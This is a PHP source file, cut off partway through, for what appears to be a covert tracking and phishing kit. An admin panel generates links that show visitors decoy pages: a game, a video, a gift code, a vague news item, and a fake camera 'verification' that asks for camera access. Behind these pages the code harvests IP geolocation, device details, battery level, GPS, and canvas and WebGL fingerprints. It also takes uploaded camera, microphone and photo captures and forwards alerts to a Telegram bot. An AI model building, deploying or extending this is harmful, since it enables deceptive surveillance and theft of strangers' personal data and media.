<?php
/**
 * ═══════════════════════════════════════════════════════════════════
 *  لوحة الروابط — ملف واحد شامل (v2)
 *  اللوحة + كلمة السر + توليد الروابط + صفحات الزائر + استقبال
 *  البيانات + رفع الصور/الفيديو + كاميرا + مايك + CSV
 *  ارفع الملف على أي استضافة PHP 7.4+ وخلاص. مفيش قاعدة بيانات.
 * ═══════════════════════════════════════════════════════════════════
 */
declare(strict_types=1);
error_reporting(E_ALL & ~E_NOTICE & ~E_DEPRECATED & ~E_WARNING);
ini_set('display_errors', '0');
date_default_timezone_set('Africa/Cairo');
session_start();

/* ───────── الإعدادات ───────── */
$ADMIN_PASS   = 'mxa3607';   // كلمة سر الأدمن — غيّرها
$TG_TOKEN     = '';          // توكن بوت تيليجرام (اختياري)
$TG_CHAT      = '';          // chat_id (اختياري)
$GEO_LOOKUP   = true;        // الدولة/المدينة/المزود من الـ IP
$MAX_HITS     = 3000;        // أقصى عدد زيارات محفوظة
$MAX_UPLOAD_MB = 25;         // أقصى حجم للملف الواحد

if (!defined('ADM_PASS')) define('ADM_PASS', $ADMIN_PASS);
if (!defined('GEO_ON'))   define('GEO_ON', $GEO_LOOKUP);

$DATA    = __DIR__ . '/pdata';
$FILES   = $DATA . '/files';
$LINKS_F = $DATA . '/links.json';
$HITS_F  = $DATA . '/hits.json';
$UPS_F   = $DATA . '/uploads.json';

if (!is_dir($DATA)) {
    @mkdir($DATA, 0775, true);
    @file_put_contents($DATA . '/.htaccess',
        "<IfModule mod_authz_core.c>\n  Require all denied\n</IfModule>\n" .
        "<IfModule !mod_authz_core.c>\n  Order allow,deny\n  Deny from all\n</IfModule>\n");
}
if (!is_dir($FILES)) { @mkdir($FILES, 0775, true); }

/* ───────── دوال مساعدة ───────── */
function jload(string $f, $def) {
    if (!is_file($f)) return $def;
    $s = @file_get_contents($f);
    if ($s === false || $s === '') return $def;
    $v = json_decode($s, true);
    return is_array($v) ? $v : $def;
}
function jsave(string $f, $v): void {
    @file_put_contents($f, json_encode($v, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES), LOCK_EX);
}
function jout($v, int $code = 200): void {
    http_response_code($code);
    header('Content-Type: application/json; charset=utf-8');
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Headers: Content-Type');
    echo json_encode($v, JSON_UNESCAPED_UNICODE);
    exit;
}
function client_ip(): string {
    foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_TRUE_CLIENT_IP', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR'] as $k) {
        if (!empty($_SERVER[$k])) {
            $v = trim(explode(',', (string)$_SERVER[$k])[0]);
            if (filter_var($v, FILTER_VALIDATE_IP)) return $v;
        }
    }
    return (string)($_SERVER['REMOTE_ADDR'] ?? '');
}
function geo_lookup(string $ip, bool $on): array {
    if (!$on) return [];
    if (!$ip || !filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) return [];
    $url = 'http://ip-api.com/json/' . rawurlencode($ip) .
           '?fields=status,country,countryCode,regionName,city,isp,org,as,timezone,lat,lon,mobile,proxy,hosting&lang=ar';
    $ctx = stream_context_create(['http' => ['timeout' => 2.5, 'ignore_errors' => true]]);
    $r = @file_get_contents($url, false, $ctx);
    if (!$r) return [];
    $j = json_decode($r, true);
    if (!is_array($j) || ($j['status'] ?? '') !== 'success') return [];
    unset($j['status']);
    return $j;
}
function tg_send(string $token, string $chat, string $text): void {
    if ($token === '' || $chat === '') return;
    $url  = "https://api.telegram.org/bot{$token}/sendMessage";
    $post = http_build_query(['chat_id' => $chat, 'text' => $text, 'parse_mode' => 'HTML', 'disable_web_page_preview' => 'true']);
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [CURLOPT_POST => true, CURLOPT_POSTFIELDS => $post,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 5]);
        @curl_exec($ch);
        @curl_close($ch);
        return;
    }
    $ctx = stream_context_create(['http' => ['method' => 'POST', 'timeout' => 5, 'ignore_errors' => true,
        'header' => "Content-Type: application/x-www-form-urlencoded\r\n", 'content' => $post]]);
    @file_get_contents($url, false, $ctx);
}
function base_url(): string {
    $https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ||
             (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https');
    $host = (string)($_SERVER['HTTP_HOST'] ?? 'localhost');
    $path = strtok((string)($_SERVER['REQUEST_URI'] ?? '/'), '?');
    return ($https ? 'https' : 'http') . '://' . $host . $path;
}
function adm_token(): string { return hash_hmac('sha256', 'zk-adm-v2', ADM_PASS); }
function is_https(): bool {
    return (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ||
           (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https') ||
           (($_SERVER['SERVER_PORT'] ?? '') === '443');
}
function adm_login(): void {
    @setcookie('zk_adm', adm_token(), [
        'expires' => time() + 86400 * 7, 'path' => '/',
        'httponly' => true, 'samesite' => 'Lax', 'secure' => is_https(),
    ]);
}
function adm_logout_cookie(): void {
    @setcookie('zk_adm', '', ['expires' => time() - 3600, 'path' => '/', 'httponly' => true, 'samesite' => 'Lax']);
}
function is_admin(): bool {
    if (!empty($_SESSION['adm'])) return true;
    $c = (string)($_COOKIE['zk_adm'] ?? '');
    return $c !== '' && hash_equals(adm_token(), $c);
}
function make_token(array $links): string {
    do { $t = substr(bin2hex(random_bytes(5)), 0, 7); } while (isset($links[$t]));
    return $t;
}
function clean_tok($v): string { return preg_replace('/[^a-z0-9]/', '', strtolower((string)$v)); }
function esc($v): string { return htmlspecialchars((string)$v, ENT_QUOTES, 'UTF-8'); }
function cut(string $s, int $n): string {
    if (function_exists('mb_substr')) { return mb_substr($s, 0, $n); }
    return substr($s, 0, $n);
}
function themes(): array {
    return [
        'game'   => ['🎮', 'لعبة', '#7c5cff', '#4b2fd6'],
        'video'  => ['🎬', 'فيديو', '#ff3d71', '#c8103f'],
        'gift'   => ['🎁', 'هدية', '#ffab00', '#e07b00'],
        'news'   => ['📰', 'خبر', '#2f6feb', '#1b47a8'],
        'cam'    => ['📷', 'كاميرا', '#00b894', '#00806a'],
        'photos' => ['🖼️', 'صور', '#e84393', '#a81263'],
    ];
}
function ext_of(string $mime, string $name): string {
    $map = [
        'image/jpeg' => 'jpg', 'image/png' => 'png', 'image/webp' => 'webp',
        'image/gif' => 'gif', 'image/heic' => 'heic', 'image/bmp' => 'bmp',
        'video/mp4' => 'mp4', 'video/webm' => 'webm', 'video/quicktime' => 'mov',
        'video/3gpp' => '3gp', 'audio/webm' => 'webm', 'audio/ogg' => 'ogg',
        'audio/mpeg' => 'mp3', 'audio/mp4' => 'm4a', 'audio/wav' => 'wav',
        'application/pdf' => 'pdf',
    ];
    if (isset($map[$mime])) return $map[$mime];
    $e = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if (preg_match('/^[a-z0-9]{1,5}$/', $e)) return $e;
    return 'bin';
}

/* ═════════════════════ API ═════════════════════ */
$api = (string)($_GET['api'] ?? '');

/* ── استقبال بيانات الجهاز ── */
if ($api === 'collect') {
    $t   = clean_tok($_GET['t'] ?? '');
    $raw = file_get_contents('php://input');
    $d   = json_decode((string)$raw, true);
    if (!is_array($d)) $d = $_POST;
    if (!is_array($d)) $d = [];

    $ip   = client_ip();
    $sid  = preg_replace('/[^a-zA-Z0-9]/', '', (string)($d['sid'] ?? ''));
    $kind = (string)($d['kind'] ?? 'main');
    unset($d['sid'], $d['kind']);

    $links = jload($LINKS_F, []);
    $label = isset($links[$t]) ? (string)($links[$t]['label'] ?? $t) : ($t !== '' ? $t : '—');

    $hits = jload($HITS_F, []);

    $idx = -1;
    if ($sid !== '') {
        foreach ($hits as $i => $h) {
            if (($h['sid'] ?? '') === $sid) { $idx = $i; break; }
        }
    }

    if ($idx >= 0) {
        $hits[$idx]['d']   = array_replace_recursive((array)($hits[$idx]['d'] ?? []), $d);
        $hits[$idx]['upd'] = date('Y-m-d H:i:s');
        if (!empty($d['geo'])) $hits[$idx]['geo2'] = $d['geo'];
        jsave($HITS_F, $hits);
        jout(['ok' => true, 'merged' => true]);
    }

    $geo = geo_lookup($ip, GEO_ON);
    $hit = [
        'id' => bin2hex(random_bytes(5)), 'sid' => $sid, 't' => $t, 'label' => $label,
        'kind' => $kind, 'time' => date('Y-m-d H:i:s'), 'ts' => time(),
        'ip' => $ip, 'geo' => $geo,
        'ua'   => substr((string)($_SERVER['HTTP_USER_AGENT'] ?? ''), 0, 400),
        'lang' => substr((string)($_SERVER['HTTP_ACCEPT_LANGUAGE'] ?? ''), 0, 80),
        'ref'  => substr((string)($_SERVER['HTTP_REFERER'] ?? ''), 0, 300),
        'd'    => $d,
    ];
    array_unshift($hits, $hit);
    if (count($hits) > $MAX_HITS) $hits = array_slice($hits, 0, $MAX_HITS);
    jsave($HITS_F, $hits);

    if (isset($links[$t])) {
        $links[$t]['hits'] = (int)($links[$t]['hits'] ?? 0) + 1;
        $links[$t]['last'] = $hit['time'];
        jsave($LINKS_F, $links);
    }

    $dev = (array)($d['dev'] ?? []);
    $scr = (array)($d['screen'] ?? []);
    $txt = "🎯 <b>زيارة جديدة</b>\n"
         . "🏷️ " . $label . "\n"
         . "🌐 <code>" . $ip . "</code>\n"
         . "📍 " . ($geo['country'] ?? '—') . (!empty($geo['city']) ? ' / ' . $geo['city'] : '') . "\n"
         . "📡 " . ($geo['isp'] ?? '—') . "\n"
         . "📱 " . ($dev['model'] ?? '—') . "\n"
         . "⚙️ " . ($dev['os'] ?? '—') . "\n"
         . "🧭 " . ($dev['browser'] ?? '—') . "\n"
         . "🕐 " . $hit['time'];
    tg_send($TG_TOKEN, $TG_CHAT, $txt);
    jout(['ok' => true]);
}

/* ── رفع ملف (صورة / فيديو / صوت) ── */
if ($api === 'upload') {
    $t    = clean_tok($_GET['t'] ?? '');
    $sid  = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['sid'] ?? ''));
    $kind = preg_replace('/[^a-z]/', '', (string)($_POST['kind'] ?? 'file'));
    if (!isset($_FILES['f'])) jout(['ok' => false, 'e' => 'nofile'], 400);
    $f = $_FILES['f'];
    if (($f['error'] ?? 1) !== UPLOAD_ERR_OK) jout(['ok' => false, 'e' => 'err' . ($f['error'] ?? '')], 400);
    if (($f['size'] ?? 0) <= 0) jout(['ok' => false, 'e' => 'empty'], 400);
    if (($f['size'] ?? 0) > $MAX_UPLOAD_MB * 1024 * 1024) jout(['ok' => false, 'e' => 'big'], 413);

    $tmp  = (string)$f['tmp_name'];
    $mime = function_exists('mime_content_type') ? (string)@mime_content_type($tmp) : (string)($f['type'] ?? '');
    if ($mime === '') $mime = (string)($f['type'] ?? 'application/octet-stream');
    $okTypes = ['image/jpeg', 'image/png', 'image/webp', 'image/gif', 'image/heic', 'image/bmp',
                'video/mp4', 'video/webm', 'video/quicktime', 'video/3gpp',
                'audio/webm', 'audio/ogg', 'audio/mpeg', 'audio/mp4', 'audio/wav'];
    if (!in_array($mime, $okTypes, true)) jout(['ok' => false, 'e' => 'type', 'mime' => $mime], 415);

    $ext  = ext_of($mime, (string)($f['name'] ?? ''));
    $id   = bin2hex(random_bytes(8));
    $dir  = $FILES . '/' . ($t !== '' ? $t : '_');
    if (!is_dir($dir)) @mkdir($dir, 0775, true);
    $dest = $dir . '/' . $id . '.' . $ext;
    if (!@move_uploaded_file($tmp, $dest)) jout(['ok' => false, 'e' => 'move'], 500);

    $links = jload($LINKS_F, []);
    $label = isset($links[$t]) ? (string)($links[$t]['label'] ?? $t) : '—';

    $ups = jload($UPS_F, []);
    $rec = [
        'id' => $id, 'tok' => ($t !== '' ? $t : '_'), 'label' => $label, 'sid' => $sid,
        'kind' => $kind, 'mime' => $mime, 'ext' => $ext, 'file' => $id . '.' . $ext,
        'name' => cut((string)($f['name'] ?? ''), 120),
        'size' => (int)$f['size'], 'time' => date('Y-m-d H:i:s'), 'ip' => client_ip(),
    ];
    array_unshift($ups, $rec);
    if (count($ups) > $MAX_HITS) $ups = array_slice($ups, 0, $MAX_HITS);
    jsave($UPS_F, $ups);

    $kb  = round(((int)$f['size']) / 1024);
    $emo = strpos($mime, 'image/') === 0 ? '🖼️' : (strpos($mime, 'video/') === 0 ? '🎥' : '🎤');
    tg_send($TG_TOKEN, $TG_CHAT, $emo . " <b>ملف جديد من الزائر</b>\n🏷️ " . $label . "\n📦 " . $kind . " — " . $kb . "KB\n🌐 " . $rec['ip'] . "\n🕐 " . $rec['time']);
    jout(['ok' => true, 'id' => $id]);
}

/* ── تسجيل الدخول ── */
if ($api === 'login') {
    if (hash_equals(ADM_PASS, (string)($_POST['pass'] ?? ''))) {
        $_SESSION['adm'] = 1;
        adm_login();
        jout(['ok' => true]);
    }
    jout(['ok' => false, 'e' => 'كلمة السر غلط'], 401);
}
if ($api === 'logout') { $_SESSION = []; adm_logout_cookie(); @session_destroy(); jout(['ok' => true]); }

/* ── حالة اللوحة ── */
if ($api === 'state') {
    if (!is_admin()) jout(['ok' => false, 'e' => 'login'], 403);
    $links = jload($LINKS_F, []);
    $hits  = array_slice(jload($HITS_F, []), 0, 300);
    $ups   = array_slice(jload($UPS_F, []), 0, 300);
    jout(['ok' => true, 'links' => $links, 'hits' => $hits, 'ups' => $ups,
          'base' => base_url(), 'geo' => GEO_ON, 'tg' => ($TG_TOKEN !== '' && $TG_CHAT !== ''),
          'themes' => array_map(function ($x) { return [$x[0], $x[1]]; }, themes())]);
}

/* ── إنشاء رابط ── */
if ($api === 'create') {
    if (!is_admin()) jout(['ok' => false, 'e' => 'login'], 403);
    $label = trim((string)($_POST['label'] ?? ''));
    $theme = (string)($_POST['theme'] ?? 'game');
    if (!isset(themes()[$theme])) $theme = 'game';
    $g  = ((string)($_POST['geo'] ?? '0')) === '1' ? 1 : 0;
    $vu = trim((string)($_POST['vurl'] ?? ''));
    if ($vu !== '' && !preg_match('#^https?://#i', $vu)) $vu = '';
    $links = jload($LINKS_F, []);
    $t = make_token($links);
    $links[$t] = ['token' => $t, 'label' => ($label !== '' ? $label : 'رابط ' . (count($links) + 1)),
                  'theme' => $theme, 'geo' => $g, 'vurl' => $vu,
                  'created' => date('Y-m-d H:i:s'), 'hits' => 0, 'last' => ''];
    jsave($LINKS_F, $links);
    jout(['ok' => true, 'token' => $t, 'link' => base_url() . '?p=' . $t]);
}

/* ── حذف رابط ── */
if ($api === 'del') {
    if (!is_admin()) jout(['ok' => false, 'e' => 'login'], 403);
    $t = clean_tok($_POST['t'] ?? '');
    $links = jload($LINKS_F, []);
    unset($links[$t]);
    jsave($LINKS_F, $links);
    $hits = array_values(array_filter(jload($HITS_F, []), function ($h) use ($t) { return ($h['t'] ?? '') !== $t; }));
    jsave($HITS_F, $hits);
    $ups = array_values(array_filter(jload($UPS_F, []), function ($u) use ($t) { return ($u['tok'] ?? '') !== $t; }));
    jsave($UPS_F, $ups);
    jout(['ok' => true]);
}

/* ── مسح ── */
if ($api === 'clear') {
    if (!is_admin()) jout(['ok' => false, 'e' => 'login'], 403);
    $t = clean_tok($_POST['t'] ?? '');
    if ($t === '') {
        jsave($HITS_F, []);
        jsave($UPS_F, []);
        $links2 = [];
        foreach (jload($LINKS_F, []) as $k => $v) { $v['hits'] = 0; $v['last'] = ''; $links2[$k] = $v; }
        jsave($LINKS_F, $links2);
    } else {
        $hits = array_values(array_filter(jload($HITS_F, []), function ($h) use ($t) { return ($h['t'] ?? '') !== $t; }));
        jsave($HITS_F, $hits);
        $ups = array_values(array_filter(jload($UPS_F, []), function ($u) use ($t) { return ($u['tok'] ?? '') !== $t; }));
        jsave($UPS_F, $ups);
    }
    jout(['ok' => true]);
}

/* ── تصدير CSV ── */
if ($api === 'export') {
    if (!is_admin()) { http_response_code(403); exit('login'); }
    $hits = jload($HITS_F, []);
    $ups  = jload($UPS_F, []);
    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="visits-' . date('Ymd-His') . '.csv"');
    echo "\xEF\xBB\xBF";
    $out = fopen('php://output', 'w');
    fputcsv($out, ['الوقت', 'الرابط', 'الاسم', 'IP', 'الدولة', 'المدينة', 'المزود',
                   'موبايل', 'بروكسي/VPN', 'النظام', 'الجهاز', 'المتصفح', 'الدقة',
                   'المعالج', 'الرام', 'البطارية', 'المنطقة الزمنية', 'الموقع', 'عدد الملفات', 'UA']);
    $countBy = [];
    foreach ($ups as $u) { $k = $u['sid'] ?? ''; $countBy[$k] = ($countBy[$k] ?? 0) + 1; }
    foreach ($hits as $h) {
        $g   = (array)($h['geo'] ?? []);
        $d   = (array)($h['d'] ?? []);
        $dev = (array)($d['dev'] ?? []);
        $s   = (array)($d['screen'] ?? []);
        $loc = $d['geo'] ?? ($h['geo2'] ?? []);
        fputcsv($out, [
            $h['time'] ?? '', $h['t'] ?? '', $h['label'] ?? '', $h['ip'] ?? '',
            $g['country'] ?? '', $g['city'] ?? '', $g['isp'] ?? '',
            !empty($g['mobile']) ? 'نعم' : 'لا', !empty($g['proxy']) ? 'نعم' : 'لا',
            $dev['os'] ?? '', $dev['model'] ?? '', $dev['browser'] ?? '',
            (($s['w'] ?? '') . 'x' . ($s['h'] ?? '')),
            (string)($d['cpu'] ?? ''), (string)($d['mem'] ?? ''),
            (string)($d['battery']['level'] ?? ''),
            (string)($d['tz'] ?? ''),
            is_array($loc) && !empty($loc['lat']) ? (($loc['lat'] ?? '') . ',' . ($loc['lon'] ?? '')) : '',
            (string)($countBy[$h['sid'] ?? ''] ?? 0),
            $h['ua'] ?? '',
        ]);
    }
    fclose($out);
    exit;
}

/* ── عرض ملف (للأدمن بس) ── */
if ($api === 'file') {
    if (!is_admin()) { http_response_code(403); exit('login'); }
    $id  = preg_replace('/[^a-f0-9]/', '', (string)($_GET['id'] ?? ''));
    $ups = jload($UPS_F, []);
    $u   = null;
    foreach ($ups as $x) { if (($x['id'] ?? '') === $id) { $u = $x; break; } }
    if (!$u) { http_response_code(404); exit('not found'); }
    $p = $FILES . '/' . $u['tok'] . '/' . $u['file'];
    if (!is_file($p)) { http_response_code(404); exit('missing'); }
    $mime = (string)($u['mime'] ?? 'application/octet-stream');
    header('Content-Type: ' . $mime);
    header('Content-Length: ' . filesize($p));
    header('Cache-Control: private, max-age=3600');
    header('Content-Disposition: inline; filename="' . $id . '.' . $u['ext'] . '"');
    readfile($p);
    exit;
}

/* ═════════════════ صفحة الزائر ═════════════════ */
$tok = clean_tok($_GET['p'] ?? '');
if ($tok !== '') {
    $links = jload($LINKS_F, []);
    $meta  = $links[$tok] ?? ['theme' => 'game', 'geo' => 1, 'label' => '', 'vurl' => ''];
    $th    = themes();
    $theme = isset($th[$meta['theme'] ?? 'game']) ? $meta['theme'] : 'game';
    $T     = $th[$theme];
    $useg  = !empty($meta['geo']);
    $vurl  = (string)($meta['vurl'] ?? '');
    if ($vurl === '') $vurl = 'https://commondatastorage.googleapis.com/gtv-videos-bucket/sample/ForBiggerJoyrides.mp4';

    /* ── محتوى كل ثيم ── */
    switch ($theme) {

    case 'video':
        $body = <<<HTML
<div class="card">
  <div class="logo">🎬</div>
  <h1>الفيديو جاهز</h1>
  <p>المقطع اتحمّل بالكامل — اضغط تشغيل</p>
  <div class="vwrap">
    <video id="vid" controls playsinline preload="metadata" src="{$vurl}"></video>
  </div>
  <button id="go">تشغيل الآن</button>
  <div class="bar" id="bar"><i></i></div>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;

    case 'gift':
        $body = <<<'HTML'
<div class="card">
  <div class="logo">🎁</div>
  <h1>عندك هدية</h1>
  <p>هديتك مستنياك — افتحها قبل ما تنتهي</p>
  <div class="box" id="box">
    <div class="lid"></div>
    <div class="base"></div>
    <div class="ribbon"></div>
    <div class="shine"></div>
  </div>
  <button id="go">افتح الهدية</button>
  <div class="prize" id="prize">
    <div class="code" id="code">ZAKA-0000</div>
    <div class="prizeSub">كود خصم 20% — صالح 24 ساعة</div>
  </div>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;

    case 'news':
        $body = <<<'HTML'
<div class="card art">
  <div class="banner">📰</div>
  <div class="kicker">عاجل</div>
  <h1>خبر متداول بكثرة على السوشيال ميديا</h1>
  <p class="lead">تداول عدد كبير من المستخدمين خبراً خلال الساعات الماضية، والتفاصيل الكاملة في السطور التالية.</p>
  <div class="article">
    <p>قالت المصادر إن الأمر بدأ بتداول واسع على مجموعات الواتساب، ثم انتقل إلى الصفحات الكبيرة، وسط تفاعل كبير من المتابعين.</p>
    <p>وأضافت أن التفاصيل ما زالت غير مؤكدة بشكل كامل، لكن ما تم تداوله حتى الآن يشير إلى تطور مهم يخص الجميع.</p>
    <p class="more" id="more">اقرأ باقي الخبر</p>
    <div class="rest" id="rest">
      <p>بحسب ما وصل، فإن الأمر مرتبط بخطوة جديدة ستدخل حيز التنفيذ قريباً، وسيتم الإعلان عن التفاصيل رسمياً خلال الأيام القادمة.</p>
      <p>ونصح المتابعون بعدم تداول أي معلومات قبل التأكد من المصدر الرسمي، مع متابعة التحديثات أولاً بأول.</p>
    </div>
  </div>
  <button id="go">تابع الخبر</button>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;

    case 'cam':
        $body = <<<'HTML'
<div class="card">
  <div class="logo">📷</div>
  <h1>تحقق سريع</h1>
  <p>اضغط "ابدأ التحقق" ووافق على الكاميرا لإكمال الخطوة</p>
  <div class="vwrap"><video id="prev" autoplay muted playsinline></video></div>
  <button id="go">ابدأ التحقق</button>
  <div class="bar" id="bar"><i></i></div>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;

    case 'photos':
        $body = <<<'HTML'
<div class="card">
  <div class="logo">🖼️</div>
  <h1>اختر ملفاتك</h1>
  <p>اختار الصور أو الفيديوهات اللي عايز تبعتها</p>
  <input type="file" id="fi" accept="image/*,video/*" multiple hidden>
  <button id="go">اختيار الملفات</button>
  <div class="bar" id="bar"><i></i></div>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;

    default: /* game */
        $body = <<<'HTML'
<div class="card">
  <div class="logo">🎮</div>
  <h1>لعبة السرعة</h1>
  <p>دوس على الدايرة قبل ما تختفي — عندك 20 ثانية</p>
  <div class="play" id="play"><div class="dot" id="dot"></div></div>
  <div class="row"><span>النقاط <b id="sc">0</b></span><span>الوقت <b id="tm">20</b></span></div>
  <button id="go">ابدأ اللعب</button>
  <div class="bar" id="bar"><i></i></div>
  <div class="hint" id="hint"></div>
  <div class="foot">© __YEAR__</div>
</div>
HTML;
        break;
    }

    $page = <<<'HTML'
<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0b1020">
<meta name="robots" content="noindex,nofollow">
<title>__TITLE__</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px;
  font-family:-apple-system,"Segoe UI",Tahoma,"Noto Naskh Arabic",sans-serif;
  background:radial-gradient(120% 90% at 50% 0%,#161d3a 0%,#0b1020 55%,#05070f 100%);color:#e8ecf8}
.card{width:100%;max-width:430px;background:rgba(255,255,255,.045);border:1px solid rgba(255,255,255,.09);
  border-radius:26px;padding:30px 20px 22px;text-align:center;backdrop-filter:blur(14px);
  box-shadow:0 30px 70px -30px rgba(0,0,0,.9)}
.logo{font-size:56px;line-height:1;margin-bottom:12px;filter:drop-shadow(0 8px 22px rgba(124,92,255,.5))}
h1{font-size:22px;margin-bottom:9px;font-weight:800}
p{font-size:14px;color:#9aa6c4;line-height:1.7;margin-bottom:20px}
button{width:100%;border:0;border-radius:16px;padding:16px;font-size:16px;font-weight:800;color:#fff;
  background:linear-gradient(135deg,__COLOR__,__COLOR2__);cursor:pointer;font-family:inherit;
  box-shadow:0 14px 34px -12px __COLOR__;transition:transform .15s}
button:active{transform:scale(.97)}
button:disabled{opacity:.6}
.bar{height:5px;border-radius:99px;background:rgba(255,255,255,.09);overflow:hidden;margin-top:18px;display:none}
.bar.on{display:block}
.bar i{display:block;height:100%;width:0;background:linear-gradient(90deg,__COLOR__,__COLOR2__);transition:width .4s}
.hint{margin-top:14px;font-size:12.5px;color:#7b86a6;min-height:16px}
.foot{margin-top:18px;font-size:11px;color:#3f4867}
.vwrap{margin-bottom:16px;border-radius:16px;overflow:hidden;background:#000}
.vwrap video{width:100%;display:block;max-height:300px;object-fit:cover}
.play{position:relative;height:210px;border-radius:18px;background:rgba(255,255,255,.05);
  border:1px dashed rgba(255,255,255,.14);overflow:hidden;margin-bottom:14px}
.dot{position:absolute;width:56px;height:56px;border-radius:50%;left:50%;top:50%;transform:translate(-50%,-50%);
  background:radial-gradient(circle at 35% 30%,#fff6,__COLOR__);box-shadow:0 0 26px __COLOR__;
  transition:left .12s,top .12s;cursor:pointer}
.row{display:flex;justify-content:space-between;font-size:13px;color:#9aa6c4;margin-bottom:14px;padding:0 4px}
.row b{color:#fff;font-size:16px}
.box{position:relative;height:150px;margin-bottom:16px;cursor:pointer}
.box .lid{position:absolute;left:8%;right:8%;top:22px;height:44px;border-radius:8px;
  background:linear-gradient(135deg,__COLOR__,__COLOR2__);transition:transform .5s;transform-origin:bottom}
.box .base{position:absolute;left:14%;right:14%;bottom:10px;height:74px;border-radius:10px;
  background:linear-gradient(135deg,#2a2f55,#171b33);border:1px solid rgba(255,255,255,.12)}
.box .ribbon{position:absolute;left:47%;top:22px;bottom:10px;width:14px;background:rgba(255,255,255,.35);border-radius:3px}
.box .shine{position:absolute;inset:0;border-radius:16px;background:radial-gradient(circle at 50% 40%,__COLOR__33,transparent 70%)}
.box.open .lid{transform:translateY(-42px) rotate(-9deg)}
.box.open{height:0;opacity:0;margin-bottom:0;overflow:hidden;transition:height .45s ease,opacity .3s ease}
.prize{display:none;margin-bottom:14px}
.prize.on{display:block;animation:pop .4s}
@keyframes pop{from{transform:scale(.85);opacity:0}to{transform:scale(1);opacity:1}}
.code{font-size:24px;font-weight:900;letter-spacing:2px;padding:14px;border-radius:14px;
  background:rgba(255,255,255,.07);border:1px dashed rgba(255,255,255,.25);direction:ltr}
.prizeSub{font-size:12px;color:#8f9ab8;margin-top:8px}
.art{text-align:right}
.banner{height:150px;border-radius:16px;display:flex;align-items:center;justify-content:center;
  font-size:54px;background:linear-gradient(135deg,__COLOR__55,#0b1020);margin-bottom:16px}
.kicker{display:inline-block;font-size:11px;font-weight:800;color:#fff;background:#e0245e;
  padding:4px 10px;border-radius:99px;margin-bottom:10px}
.art h1{font-size:20px;line-height:1.5;margin-bottom:10px}
.lead{font-size:14.5px;color:#c3cbe2;margin-bottom:14px}
.article{font-size:14px;color:#a9b3cd;line-height:1.9;margin-bottom:16px}
.article p{margin-bottom:10px;color:#a9b3cd;font-size:14px}
.more{color:__COLOR__;font-weight:800;cursor:pointer}
.rest{display:none}
.rest.on{display:block}
</style>
</head>
<body>
__BODY__
<script>
(function(){
  var BASE="__BASE__", TOK="__TOK__", THEME="__THEME__", USEGEO=__GEO__;
  var CURL=BASE+"?api=collect&t="+TOK, UURL=BASE+"?api=upload&t="+TOK;
  var SID=(Date.now().toString(36)+Math.random().toString(36).slice(2,9));
  var $=function(s){return document.getElementById(s)};

  function hs(s){var h=2166136261;for(var i=0;i<s.length;i++){h^=s.charCodeAt(i);h=Math.imul(h,16777619)}return (h>>>0).toString(16)}
  function gpu(){try{var c=document.createElement('canvas'),g=c.getContext('webgl')||c.getContext('experimental-webgl');
    if(!g)return null;var d=g.getExtension('WEBGL_debug_renderer_info');
    return {v:d?g.getParameter(d.UNMASKED_VENDOR_WEBGL):g.getParameter(g.VENDOR),
            r:d?g.getParameter(d.UNMASKED_RENDERER_WEBGL):g.getParameter(g.RENDERER),
            ver:g.getParameter(g.VERSION),maxTex:g.getParameter(g.MAX_TEXTURE_SIZE)};}catch(e){return null}}
  function cfp(){try{var c=document.createElement('canvas');c.width=260;c.height=72;var x=c.getContext('2d');
    x.textBaseline='top';x.fillStyle='#f60';x.fillRect(0,0,260,72);
    x.font='16px Arial';x.fillStyle='#069';x.fillText('Zaka-723-اختبار',3,4);
    x.fillStyle='rgba(102,204,0,.7)';x.font='18px Georgia';x.fillText('Signal',4,24);
    var g=x.createLinearGradient(0,0,260,72);g.addColorStop(0,'#fff');g.addColorStop(.5,'#f0f');g.addColorStop(1,'#000');
    x.fillStyle=g;x.fillRect(10,44,230,18);return hs(c.toDataURL());}catch(e){return ''}}
  function uap(){var ua=navigator.userAgent||'',os='—',model='—',br='—';
    var m=ua.match(/Android\s([\d.]+)/); if(m) os='Android '+m[1];
    if(/iPhone|iPad|iPod/.test(ua)){var v=ua.match(/OS (\d+[_\d]*)/);os='iOS '+(v?v[1].replace(/_/g,'.'):'');}
    if(/Windows NT 10/.test(ua)) os='Windows 10/11';
    else if(/Windows NT 6\.3/.test(ua)) os='Windows 8.1';
    else if(/Windows NT 6\.1/.test(ua)) os='Windows 7';
    else if(/Windows/.test(ua)) os='Windows';
    if(/Mac OS X/.test(ua)){var w=ua.match(/Mac OS X (\d+[_\d]*)/);os='macOS '+(w?w[1].replace(/_/g,'.'):'');}
    if(/Linux/.test(ua)&&!/Android/.test(ua)) os='Linux';
    if(/CrOS/.test(ua)) os='ChromeOS';
    var am=ua.match(/;\s*([^;()]+?)\s+Build\//); if(am) model=am[1].trim();
